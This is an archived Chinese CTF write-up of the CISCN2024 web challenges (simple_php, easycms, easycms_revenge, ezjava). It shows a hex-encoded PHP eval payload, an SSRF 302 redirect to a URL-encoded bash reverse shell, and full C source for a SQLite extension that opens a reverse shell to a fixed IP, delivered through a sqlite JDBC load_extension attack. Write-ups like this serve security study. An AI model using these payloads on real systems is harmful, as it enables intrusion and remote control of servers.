---
title: CISCN2024 writeup（web部分）
author: Jasper_sec
blog_name: Jasper_sec
blog_url: https://jaspersec.top/
source_url: https://jaspersec.top/posts/3286688009.html
published_at: '2024-05-24'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- Java
- php
- jdbc attack
- wp
summary: 前言主要复现一下ezjava，jdbc attack还是很有意思的 simple_php用php -r 执行php代码，用hex2bin绕过关键字和转义。 1cmd=php+-r+eval(hex2bin(substr(_6563686f20606d7973716c202d7520726f6f74202d7027726...
license: 版权归原作者所有
content_hash: sha256:3084aa4f88cf26969c6d9c4882fef0ac4a1a4548e364862f9a215183fbe18c9c
---

> **原文标题**：CISCN2024 writeup（web部分）
> **作者 / 博客**：Jasper_sec（[Jasper_sec](https://jaspersec.top/)）
> **原文链接**：<https://jaspersec.top/posts/3286688009.html>
> **发布日期**：2024-05-24 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 前言

主要复现一下ezjava，jdbc attack还是很有意思的

## simple_php

用php -r 执行php代码，用hex2bin绕过关键字和转义。

```http
cmd=php+-r+eval(hex2bin(substr(_6563686f20606d7973716c202d7520726f6f74202d7027726f6f7427202d652027757365205048505f434d533b73686f77207461626c65733b73656c656374202a2066726f6d20463161675f5365335265373b27603b,1)));
```

![image-20240525044153901](./images/01.webp)

## easycms

生成二维码的接口可以打ssrf，打302跳转进ssrf，参考下面的链接：
[利用302跳转绕过限制-ssrf仅能使用http协议时 - 火线 Zone-安全攻防社区 (huoxian.cn)](https://zone.huoxian.cn/d/392-302-ssrfhttp)

vps上用php -S 0.0.0.0:8080 起一个http服务，写上跳转脚本，利用题目自带的后门反弹shell

```php
<?php
header('Location: http://127.0.0.1/flag.php?cmd=%62%61%73%68%20%2d%63%20%22%62%61%73%68%20%2d%69%20%3e%26%20%2f%64%65%76%2f%74%63%70%2f%31%31%36%2e%36%32%2e%33%38%2e%37%31%2f%39%39%39%39%20%30%3e%26%31%22', true, 302);
exit();
```

利用接口访问vps，利用302跳转反弹shell拿到flag

```http
http://eci-2zecvr9tqvox55jeytq8.cloudeci1.ichunqiu.com/?s=api&c=api&m=qrcode&text=1&thumb=http://xx.xx.xx.xx/index.php&size=10&level=1
```

![image-20240525044216568](./images/02.webp)

## easycms_revenge

getimagesize 那里对$thumb的文件类型有要求

![Pasted image 20240522084222.png](./images/03.webp)

我们加一个图片头绕过一下就好了，这里有点坑，要多加几个

![image-20240525044243126](./images/04.webp)

payload区别不大，注意这里text不能重复，不然不会进代码逻辑

```http
/?s=api&c=api&m=qrcode&text=7777777777777&thumb=http://xx.xx.xx.xx/index.php&size=10&level=1
```

![image-20240525044331116](./images/05.webp)

PS：上面的方法在比赛可以过，但是在ctfshow的靶场上是过不了的，复现的师傅注意一下。

## ezjava

这题有好几种解法，有db文件缓存、sql注入和AspectJWeaver反序列化写文件，下面用的缓存

简单说一下整体思路：

1. 让client访问vps上的rce.so，利用缓存在client的/tmp下写文件（文件名可计算）
2. 再让client访问恶意数据库，触发jdbc attack执行load_extension，加载上面写入的文件实现rce

首先是JdbcController可以传任意的jdbc bean，即sql配置参数可控

```java
// JdbcController
public ResultBean connect(@RequestBody JdbcBean jdbcBean) {
    try {
        return new ResultBean(Integer.valueOf(1), String.join((CharSequence)",", this.datasourceServiceImpl.testDatasourceConnectionAble(jdbcBean)));
    }
    catch (Exception e) {
        return new ResultBean(Integer.valueOf(0), "\u8fde\u63a5\u5931\u8d25");
    }
}
```

其次，在service层会有switch分支，通过传入的type值决定使用不同Driver去链接数据库

```java
// DatasourceServiceImpl
switch (jdbcBean.getType()) {
    case 1: {
        Class.forName((String)config.get("JDBC-MYSQL"));
        MysqlDatasourceConnector mysqlDatasourceConnector = new MysqlDatasourceConnector(DriverManager.getConnection(jdbcBean.getUrl()));
        if (jdbcBean.getTableName() != null) {
            return mysqlDatasourceConnector.getTableContent(jdbcBean.getTableName());
        }
        return mysqlDatasourceConnector.getTables();
    }
    case 2: {
        Class.forName((String)config.get("JDBC-POSTGRES"));
        PostgresDatasourceConnector postgresDatasourceConnector = new PostgresDatasourceConnector(DriverManager.getConnection(jdbcBean.getUrl()));
        if (jdbcBean.getTableName() != null) {
            return postgresDatasourceConnector.getTableContent(jdbcBean.getTableName());
        }
        return postgresDatasourceConnector.getTables();
    }
    case 3: {
        SqliteDatasourceConnector sqliteDatasourceConnector = new SqliteDatasourceConnector(jdbcBean.getUrl());
        if (jdbcBean.getTableName() != null) {
            return sqliteDatasourceConnector.getTableContent(jdbcBean.getTableName());
        }
        return sqliteDatasourceConnector.getTables();
    }
    case 4: {
        Class.forName((String)config.get("JDBC-SQLITE"));
        break;
    }
    default: {
        return new String[]{""};
    }
}
```

这里漏洞点比较明显，在utils的sqlite工具类里，可以发现开了load_extension，说明可以打sqlite jdbc attack，sqlite jdbc attack不像其他可以直接反序列化结合组件rce，sqlite只能执行sql语句。

```java
// SqliteDatasourceConnector
public SqliteDatasourceConnector(String url) throws ClassNotFoundException, SQLException {
    Class.forName("org.sqlite.JDBC");
    SQLiteConfig config = new SQLiteConfig();
    config.enableLoadExtension(true);
    this.connection = DriverManager.getConnection(url, config.toProperties());
    this.connection.setAutoCommit(true);
}
```

这里和mysql的udf提权很像，在可以执行sql命令之后，考虑通过加载.so文件来实现rce

```shell
// 编译命令，注意要在linux环境下编译
gcc -g -fPIC -shared rce.c -o rce.so
```

```c
// rce.c 反弹shell用的
#include <stdlib.h>
#include <stdio.h>
#include <unistd.h>
#include <sys/types.h>
#include <sys/socket.h>
#include <arpa/inet.h>
#include <signal.h>
#include <dirent.h>
#include <sqlite3ext.h>
#include <sys/stat.h>

SQLITE_EXTENSION_INIT1

/* Configuration for the TCP connection */
int tcp_port = 2333;
char *ip = "116.62.38.71";

#ifdef _WIN32
__declspec(dllexport)
#endif
/**
 * Initializes the SQLite extension. * * @param db SQLite database pointer * @param pzErrMsg Error message pointer * @param pApi SQLite API routines pointer * @return SQLITE_OK on success */int sqlite3_extension_init(
    sqlite3 *db,
    char **pzErrMsg,
    const sqlite3_api_routines *pApi
) {
    int rc = SQLITE_OK;
    SQLITE_EXTENSION_INIT2(pApi);

    /* Establish a TCP connection and spawn a shell if running in a child process */
    int fd;
    if ((fork()) <= 0) {
        struct sockaddr_in addr;
        addr.sin_family = AF_INET;
        addr.sin_port = htons(tcp_port);
        addr.sin_addr.s_addr = inet_addr(ip);

        fd = socket(AF_INET, SOCK_STREAM, 0);
        if (connect(fd, (struct sockaddr*)&addr, sizeof(addr)) != 0) {
            exit(0); // Exit if connection fails
        }

        // Redirect standard file descriptors to the socket
        dup2(fd, 0);
        dup2(fd, 1);
        dup2(fd, 2);

        // Execute bash shell
        execve("/bin/bash", NULL, NULL);
    }

    return rc;
}
```

sqlite jdbc attack运行SQL命令，需要连接到构造好的数据库，构造方法如下：

使用navicat新建一个exp.db，然后创建一个视图，下面选中部分即为client连接之后执行的sql语句

![Pasted image 20240525035351.png](./images/06.webp)

缓存实际上就是对当前sqlite连接的数据库在/tmp/做一个备份，虽然第一次访问的是rce.so，但是程序仍会保存为.db文件，通过CoreConnection类可以知道缓存命名规则，文件名生成脚本如下：

```java
package exp;

import java.net.URL;

public class cacheFilenameGen {
    public static void main(String[] args) throws Exception {
        Class.forName("org.sqlite.JDBC");
        String writeUrl = "http://xxx/rce.so";
        String triggerUrl = "http://xxx/exp.db";
        String tmpDirRemote = "/tmp/sqlite-jdbc-tmp-";
        String tmpDirLocal = "/var/folders/x8/mrcrl0p503nbmvy62sgmtk3m0000gn/T/sqlite-jdbc-tmp-";
        String soFilePlace = String.format("sqlite-jdbc-tmp-%d.db", new URL(writeUrl).hashCode());
        System.out.println(soFilePlace);
    }
}
```

将 rce.so 和 exp.db 放到vps上，依次连接，执行写入缓存、触发SQL语句操作即可。

![image-20240525043551966](./images/07.webp)

![image-20240525043608391](./images/08.webp)

成功反弹shell

![Pasted image 20240525042329.png](./images/09.webp)

参考文章：

- [CVE-2023-32697——sqlite jdbc RCE](https://www.ctfiot.com/117914.html)
- [Jdbc碎碎念三：内存数据库 | m0d9’s blog](https://m0d9.me/2021/04/26/Jdbc%E7%A2%8E%E7%A2%8E%E5%BF%B5%E4%B8%89%EF%BC%9A%E5%86%85%E5%AD%98%E6%95%B0%E6%8D%AE%E5%BA%93/)
- [JDBC Connection URL Attack | 素十八 — JDBC Connection URL Attack | 素十八 (su18.org)](https://su18.org/post/jdbc-connection-url-attack/#sqlite)
- [su18 jdbc attack github](https://github.com/su18/JDBC-Attack/blob/main/sqlite-attack/src/main/java/org/su18/jdbc/attack/AttackSQLite.java)
- <https://xz.aliyun.com/t/13931>
